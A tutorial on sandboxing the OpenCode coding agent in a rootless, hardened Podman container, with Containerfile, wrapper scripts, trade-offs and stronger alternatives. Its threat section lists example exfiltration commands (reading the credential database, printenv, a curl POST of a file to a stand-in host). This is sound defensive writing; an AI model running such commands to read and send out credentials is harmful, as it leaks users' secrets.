---
title: Sandboxing OpenCode with rootless Podman
description: Run opencode in a rootless Podman to add an extra layer of protection to your host machine.
order: 100
---

# Sandboxing OpenCode with rootless Podman

I wanted to run [OpenCode](https://opencode.ai) in a **one-shot, disposable container**, while keeping my real machine out of reach. The agent gets full shell freedom *inside* the sandbox; outside, it should see only a persistent OpenCode home volume and the current project directory.

This is a recipe for my setup, not a claim of perfect security.

---

## Goals

What I am trying to achieve:

- **Run OpenCode in a disposable rootless Podman container.**
  - `podman run --rm -it ...`
  - no SSH, no `opencode serve`, no `opencode pair`, no Compose
  - container exits when OpenCode exits; no container state is kept

- **Use rootless Podman.**
  - `--userns keep-id`
  - `--user 1000:1000`
  - `HOME=/home/sandbox`
  - avoid root-owned files on the host

- **Keep OpenCode state in one persistent named volume.**
  - volume name: `opencode-home`
  - mounted at `/home/sandbox`
  - persists config, credentials, DB, sessions, caches, logs, repos, and `nvm` state
  - `podman run --rm` removes the container, not the named volume

- **Mount only the current project.**
  - `$PWD` → `/work`
  - OpenCode starts at `/work`
  - no `$HOME`, `~/.ssh`, `~/.aws`, `/`, or other projects
  - no Podman/Docker socket
  - no extra secret mounts

- **Let the agent work freely inside the sandbox.**
  - OpenCode can run shell commands
  - full outbound network remains enabled for the model API, package downloads, etc.
  - hardened container flags reduce blast radius

- **Preinstall `nvm`.**
  - pinned `nvm` version
  - `nvm` itself is installed in the image at `/opt/nvm`
  - Node versions are installed into `/home/sandbox/.nvm`, which persists in `opencode-home`
  - Node source-build toolchain is installed

- **Store model credentials inside OpenCode, not in env vars.**
  - first run `/connect` inside the container
  - no `ANTHROPIC_API_KEY`, `OPENAI_API_KEY`, etc. env vars
  - verify with `opencode auth list`

---

## Trade-offs and what this does NOT protect against

This is **container containment**, not a full VM boundary. Please read this before copying it.

### 1. API key exfiltration is still possible

OpenCode needs a provider key. Inside this design, the key is stored in the persistent `opencode-home` volume, not passed as an env var. But **the agent can read its own credentials** and, if network egress is allowed, potentially exfiltrate them.

Examples:

```bash
cat ~/.local/share/opencode/opencode.db
printenv
curl -X POST https://example.invalid -d @some-file
```

OpenCode's exact credential storage may change; `opencode auth list` confirms storage, but don't assume a stable `auth.json` filename.

Mitigations:

- use a **dedicated provider key**, not your main personal key
- set **low spend limits**
- don't store extra secrets in the project or home volume
- use proxy-based credential injection if your threat model requires it
- consider `nono`, `inoio/agents-sandbox`, Cloudflare-style sandboxes, or a VM if you don't want real credentials inside the sandbox at all

### 2. Persistent volume poisoning is possible

The agent has write access to `/home/sandbox`. A prompt injection or compromised session could modify:

- OpenCode config
- plugins
- MCP server config
- auth/token state
- `~/.nvm`
- shell files in home
- OpenCode DB/session state
- `nvm` caches or aliases

Because `opencode-home` persists, **damage can persist across `--rm` runs**.

Mitigations:

- inspect `opencode.jsonc`, plugins, MCP servers, `.nvmrc`, and auth state
- avoid running untrusted projects in the sensitive persistent volume
- reset with `podman volume rm opencode-home`
- split auth/config and cache/state into separate volumes if needed
- consider a fresh volume per project

### 3. No native OpenCode OS sandbox

OpenCode itself has `permissions`, but those are **approval rules**, not kernel-enforced sandboxing. A `shell` allow rule doesn't make an arbitrary command safe. This container is the boundary.

### 4. Rootless container is not a VM

It shares the host kernel. A kernel exploit or Podman bug could break isolation. Rootless mode reduces the impact; it doesn't eliminate it.

### 5. Limited system package installation

Inside the hardened runtime:

- agent runs as `1000:1000`
- `no-new-privileges`
- `--cap-drop=ALL`
- `--read-only`
- nonroot home + project + tmpfs

The agent **can't `apk add` system packages at runtime**, can't `sudo`, and can't write `/etc`. It **can** install `nvm`-managed Node versions in writable `/home/sandbox/.nvm`. For Java/system packages, rebuild the image.

### 6. `nvm` is not a system package manager

`nvm` solves **Node version selection**. It doesn't solve npm supply-chain risk, system package installs, or Java packaging. Keep npm auth out of `.npmrc`, `.nvmrc`, logs, and the sandbox home.

### 7. Network is not restricted

I intentionally left full outbound network for model calls and package downloads. Exfiltration is possible. Egress filtering or proxying would be a separate design.

### 8. Only the project is host-protected, not project secrets

`$PWD` is mounted read-write. Agent can read/write project files. If the project contains `.env`, `.npmrc`, `.git` credentials, keys, or secrets, those are exposed inside. Keep secrets out of the mounted directory.

### 9. Persistent home volume is sensitive

`opencode-home` contains OpenCode auth, DB, logs, sessions, caches, `nvm`, and possibly project-derived data. Treat it like a secrets directory. Don't back it up casually or share it.

### 10. Alpine/musl + nvm caveat

Official `ghcr.io/anomalyco/opencode:2.4.2` is **Alpine + musl**, minimal. `nvm` works on Alpine, but prebuilt Node support for `linux-x64-musl` varies. `nvm` may fall back to building Node from source; the image includes a basic toolchain. For smoother `nvm`, Ubuntu + glibc is often easier.

---

## Versions used

- Host at time of writing: **Linux Mint 22.1**
- **Podman 4.9.3**, rootless verified with `podman info --format '{{.Host.Security.Rootless}}'` → `true`
- OpenCode image: `ghcr.io/anomalyco/opencode:2.4.2`
- OpenCode version: **v2.4.2**
- Official image base observed: **Alpine Linux 3.24.4**
- OpenCode already installed at `/usr/local/bin/opencode`; `opencode2 -> opencode` symlink exists
- `nvm`: **v0.41.0**, preinstalled at `/opt/nvm`
- User: `sandbox`, uid/gid `1000`
- `HOME=/home/sandbox`
- Workdir: `/work`
- Image tag built locally: `opencode-sandbox:local`

Check yours:

```bash
podman --version
podman info --format '{{.Host.Security.Rootless}}'
opencode --version
```

---

## Prerequisites

Rootless Podman on Linux. The Mint/Ubuntu package names at time of writing:

```bash
sudo apt install podman uidmap slirp4netns fuse-overlayfs dbus-user-session
```

Then verify:

```bash
podman info --format '{{.Host.Security.Rootless}}'   # expect true
podman volume ls
```

Optional for rootless user services outside this one-shot recipe:

```bash
sudo loginctl enable-linger moon
```

`loginctl enable-linger` keeps your user systemd session alive after logout. It is **not required** for this one-shot `podman run --rm -it` setup. It is relevant if you later run persistent containers or `systemd --user` services.

---

## Files

Create:

```text
opencode-sandbox/
├── Containerfile
├── bash_env
├── build.sh
└── opencode-sandbox
```

### `opencode-sandbox/Containerfile`

```dockerfile
# Containerfile for a one-shot rootless Podman sandbox.
# Base image already contains /usr/local/bin/opencode (and opencode2 symlink).
FROM ghcr.io/anomalyco/opencode:2.4.2

USER root

# Official image is minimal Alpine + sh.
# Add bash, download tools, git, CA certs, and Node-build toolchain for nvm.
RUN apk add --no-cache \
      bash \
      ca-certificates \
      curl \
      wget \
      git \
      coreutils \
      tar \
      gzip \
      xz \
      unzip \
      grep \
      sed \
      util-linux \
      findutils \
      binutils \
      build-base \
      python3 \
      openssl-dev \
      linux-headers \
      libstdc++ \
      libgcc \
      ncurses \
    && mkdir -p /work /home/sandbox /opt/nvm /etc/opencode-sandbox \
    && adduser -D -u 1000 -h /home/sandbox sandbox \
    && chown -R 1000:1000 /work /home/sandbox

# Use bash for noninteractive agent shell commands.
SHELL ["/bin/bash", "-o", "pipefail", "-c"]

# Pinned nvm version. nvm itself is installed in image; runtime versions go in $NVM_DIR.
ARG NVM_VERSION=v0.41.0

RUN curl -fsSL https://raw.githubusercontent.com/nvm-sh/nvm/${NVM_VERSION}/install.sh \
      | NVM_DIR=/opt/nvm PROFILE=/dev/null bash \
    && chmod -R a+rX /opt/nvm \
    && /bin/bash -c 'NVM_DIR=/opt/nvm; . /opt/nvm/nvm.sh; nvm --version'

COPY bash_env /etc/opencode-sandbox/bash_env

ENV HOME=/home/sandbox \
    XDG_CONFIG_HOME=/home/sandbox/.config \
    XDG_DATA_HOME=/home/sandbox/.local/share \
    XDG_STATE_HOME=/home/sandbox/.local/state \
    XDG_CACHE_HOME=/home/sandbox/.cache \
    NVM_DIR=/home/sandbox/.nvm \
    NVM_SOURCE=/opt/nvm \
    SHELL=/bin/bash \
    BASH_ENV=/etc/opencode-sandbox/bash_env \
    NPM_CONFIG_UPDATE_NOTIFIER=false

RUN mkdir -p /home/sandbox/.nvm \
    && chown -R 1000:1000 /home/sandbox \
    && chmod 0644 /etc/opencode-sandbox/bash_env

USER 1000:1000
WORKDIR /work

# Official image already has ENTRYPOINT ["opencode"].
ENTRYPOINT ["opencode"]
```

### `opencode-sandbox/bash_env`

```bash
# shellcheck shell=sh
# Sourced by noninteractive bash via BASH_ENV.

export NVM_DIR="${NVM_DIR:-$HOME/.nvm}"
export NVM_SOURCE="${NVM_SOURCE:-/opt/nvm}"

# nvm-sh is preinstalled in the image at /opt/nvm.
if [ -s /opt/nvm/nvm.sh ]; then
    . /opt/nvm/nvm.sh
fi

# If an agent installed its own nvm copy in the persistent home, source that too.
if [ -s "$NVM_DIR/nvm.sh" ]; then
    . "$NVM_DIR/nvm.sh"
fi
```

### `opencode-sandbox/opencode-sandbox`

```bash
#!/usr/bin/env bash
set -euo pipefail

IMAGE="${OPENCODE_SANDBOX_IMAGE:-opencode-sandbox:local}"
VOLUME="${OPENCODE_SANDBOX_VOLUME:-opencode-home}"

if ! command -v podman >/dev/null 2>&1; then
    echo "error: podman is required" >&2
    exit 1
fi

PROJECT="${1:-$PWD}"
if [ "$#" -gt 0 ]; then
    shift
fi

# Allow: opencode-sandbox /path/to/project -- --opencode-flag
if [ "${1:-}" = "--" ]; then
    shift
fi

if [ ! -d "$PROJECT" ]; then
    echo "error: project directory does not exist: $PROJECT" >&2
    exit 1
fi

PROJECT="$(realpath "$PROJECT")"

# Don't fail if the named volume already exists.
if ! podman volume inspect "$VOLUME" >/dev/null 2>&1; then
    podman volume create "$VOLUME" >/dev/null
fi

exec podman run --rm -it \
    --name "opencode-sandbox-$$" \
    --userns keep-id --user 1000:1000 \
    --cap-drop=ALL \
    --security-opt no-new-privileges:true \
    --read-only \
    --tmpfs /tmp:rw,exec,nosuid,size=512m \
    --tmpfs /run:rw,noexec,nosuid,size=64m \
    --pids-limit 512 \
    --memory 4g \
    -e HOME=/home/sandbox \
    -e NVM_DIR=/home/sandbox/.nvm \
    -e NVM_SOURCE=/opt/nvm \
    -e SHELL=/bin/bash \
    -e BASH_ENV=/etc/opencode-sandbox/bash_env \
    -v "$VOLUME:/home/sandbox" \
    -v "$PROJECT:/work" \
    -w /work \
    "$IMAGE" \
    /work \
    "$@"
```

### `opencode-sandbox/build.sh`

```bash
#!/usr/bin/env bash
set -euo pipefail

SCRIPT_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
cd "$SCRIPT_DIR"

exec podman build -f Containerfile -t opencode-sandbox:local .
```

Make scripts executable:

```bash
chmod +x opencode-sandbox/opencode-sandbox
chmod +x opencode-sandbox/build.sh
```

---

## Build

```bash
cd opencode-sandbox
podman build -f Containerfile -t opencode-sandbox:local .
```

Or:

```bash
cd opencode-sandbox
./build.sh
```

No Compose file is needed.

---

## Run

Using the wrapper:

```bash
cd ~/your-project
/path/to/opencode-sandbox/opencode-sandbox
```

Or add to PATH:

```bash
mkdir -p ~/.local/bin
ln -s /path/to/opencode-sandbox/opencode-sandbox ~/.local/bin/opencode-sandbox

cd ~/your-project
opencode-sandbox
```

With a specific project:

```bash
opencode-sandbox ~/your-project
```

Pass extra OpenCode args after `--`:

```bash
opencode-sandbox ~/your-project -- --model provider/model
```

### Equivalent `podman run`

```bash
podman volume inspect opencode-home >/dev/null 2>&1 || podman volume create opencode-home

podman run --rm -it \
  --name "opencode-sandbox-$$" \
  --userns keep-id --user 1000:1000 \
  --cap-drop=ALL \
  --security-opt no-new-privileges:true \
  --read-only \
  --tmpfs /tmp:rw,exec,nosuid,size=512m \
  --tmpfs /run:rw,noexec,nosuid,size=64m \
  --pids-limit 512 \
  --memory 4g \
  -e HOME=/home/sandbox \
  -e NVM_DIR=/home/sandbox/.nvm \
  -e NVM_SOURCE=/opt/nvm \
  -e SHELL=/bin/bash \
  -e BASH_ENV=/etc/opencode-sandbox/bash_env \
  -v opencode-home:/home/sandbox \
  -v "$PWD:/work" \
  -w /work \
  opencode-sandbox:local \
  /work
```

---

## First-time setup

On first run, inside the container:

```text
/connect
```

OpenCode stores provider credentials in its own storage inside `opencode-home`. No provider API key env var is needed.

Verify:

```bash
opencode auth list
opencode debug paths
```

`opencode debug paths` shows OpenCode paths inside the container. In this image, data lives under `/home/sandbox/.local/share/opencode`, config under `/home/sandbox/.config/opencode`, cache under `/home/sandbox/.cache/opencode`, state under `/home/sandbox/.local/state/opencode`, DB at `/home/sandbox/.local/share/opencode/opencode.db`, etc.

---

## `nvm` inside the sandbox

`nvm` is preinstalled, but `nvm` is **a sourced shell function**, not a standalone binary. `command -v nvm` may not show it in every shell.

Because `BASH_ENV=/etc/opencode-sandbox/bash_env`, noninteractive **bash** sources `/opt/nvm/nvm.sh`. But OpenCode might launch `/bin/sh`, so explicit sourcing is the reliable form:

```bash
source "$NVM_DIR/nvm.sh"
nvm install 22
nvm alias default 22
node -v
npm -v
```

Useful checks:

```bash
nvm --version
nvm current
nvm ls
nvm ls-remote
nvm which node
```

`nvm` doesn't need `sudo`. Node versions are installed into `/home/sandbox/.nvm`, so they persist in `opencode-home`. But it's still user-space; it can't install system packages.

Project `.nvmrc`:

```text
22
```

Then inside:

```bash
source "$NVM_DIR/nvm.sh"
nvm install
nvm use
```

Across separate shell invocations, rely on `nvm alias default`, `.nvmrc`, `nvm exec`, or explicit `source`. `nvm use` affects the current shell only.

If `nvm install` can't find prebuilt Node for Alpine musl, it may compile from source. The image includes `build-base`, `python3`, `openssl-dev`, `linux-headers`, etc. If you don't want source fallback:

```bash
NVM_NO_SOURCE_FALLBACK=1 nvm install 22
```

---

## Persistence and reset

`podman run --rm` removes the **container**. It does not remove named volume `opencode-home`.

`--rm` removes the container on exit. `opencode-home` persists unless removed. `/work` is your host project. `/tmp` and `/run` are tmpfs. `nvm` persists under `/home/sandbox/.nvm`.

Inspect:

```bash
podman volume inspect opencode-home
```

Remove one provider:

```bash
opencode auth logout <provider>
```

Reset everything OpenCode + nvm inside the sandbox volume:

```bash
podman volume rm opencode-home
```

Careful: that deletes persisted auth, config, DB, history, caches, and nvm-installed Node versions.

---

## Security notes

What I deliberately did **not** do:

- no `docker-compose.yml`
- no Podman/Docker socket
- no host `$HOME` mount
- no `~/.ssh`, `~/.aws`, `~/.gnupg`, `~/.config`, `~/.opencode`
- no `/var/run/podman/podman.sock`, `/run/user/$UID/podman/podman.sock`, `/var/run/docker.sock`
- no `/`, `/proc`, `/sys`, `/dev`
- no extra secret mounts
- no `--privileged`
- no `--network host`
- no `--network none`; full outbound is intentional here
- no published ports
- no `opencode serve`, `opencode pair`, `opencode attach`, `opencode acp`
- no `sudo` inside the sandbox
- no `--user root`
- no `opencode upgrade` inside disposable image
- no model-provider API key env var
- no system package install at runtime
- no claim this is a hard security boundary

Used hardening:

```text
rootless Podman
--userns keep-id
--user 1000:1000
non-root HOME
--cap-drop=ALL
--security-opt no-new-privileges:true
--read-only
--tmpfs /tmp
--tmpfs /run
--pids-limit 512
--memory 4g
minimal mounts
no socket
no privileged mode
no-new-privileges
resource limits
```

`--read-only` protects image FS, not `opencode-home` or `/work`, which are writable mounts. If host `.git` history can be rewritten, `.git` is inside `/work`. Use git clean state and limited credentials.

---

## Stronger alternatives

Use this recipe if you want a simple personal sandbox. Consider stronger isolation when the threat model requires it.

### gVisor

Rootless container + `no-new-privileges` + `cap-drop` reduces risk, but still shares the host kernel. **gVisor** intercepts syscalls and can reduce kernel attack surface. With Podman, run with a registered `runsc` runtime. Trade-off: compatibility/performance overhead; some things like `nvm` compiling Node or native packages may need extra care. `nvm` + `no-new-privileges` can be trickier.

### Kata / Firecracker / microVM

**MicroVM** options give the agent a separate kernel. If you want a stronger boundary than any container, look at **Kata Containers**, **Firecracker**, or microVM-based sandboxes. Requires KVM on Linux. Stronger isolation, more setup and resource cost.

### `inoio/agents-sandbox`

If you already have KVM, `agents-sandbox` runs coding agents in a microVM per project and has **host-side secret injection**. `opencode`/`opencode2` are supported. It can avoid putting real provider credentials in the agent environment. Trade-off: heavier tooling; no longer “just a simple rootless Podman wrapper.”

### `nono`

If shared-kernel container isolation is enough but credential safety is the concern, **nono** uses kernel-enforced filesystem/network restrictions and can do **proxy credential injection**: the agent sees a phantom token, real key stays outside. Trade-off: another sandbox layer; no full VM boundary.

### `Antiquete/opencode-sandbox`

OpenCode-specific alternative using official `ghcr.io/anomalyco/opencode`, seccomp guard, session persistence, Podman auto-selection, optional gVisor. Useful if you want prebuilt hardening rather than a hand-written `Containerfile`.

### `faern/agent-sandbox`

Simple rootless-Podman script for OpenCode/Claude Code. Less OpenCode-specific than this recipe, but nicely auditable.

### `amedeos/another-ai-sandbox`

Hardened rootless Podman images, read-only rootfs, tmpfs home, optional **BPF LSM command blocking**. But its `opencode` support may use OpenAI-compatible provider config instead of native OpenCode `/connect`. Trade-off: provider setup differs.

### Docker Sandboxes / `sbx`

Docker's official sandbox UX can be great, but it is Docker-centered/closed-source and may require account terms. Not the point of this Podman recipe.

---

## Minimal recipe summary

```bash
# files...
# opencode-sandbox/Containerfile
# opencode-sandbox/bash_env
# opencode-sandbox/build.sh
# opencode-sandbox/opencode-sandbox

cd opencode-sandbox
./build.sh

ln -s $PWD/opencode-sandbox ~/.local/bin/opencode-sandbox

cd ~/your-project
opencode-sandbox

# inside:
# /connect
# opencode auth list
# source "$NVM_DIR/nvm.sh"; nvm install 22; nvm alias default 22
```

No Compose. One persistent OpenCode volume. One current-project bind mount. Disposable container. `nvm` preinstalled. No provider key env var. Real key inside sandbox, readable there, exfiltratable if egress allows. Use a dedicated low-limit key. Not a VM.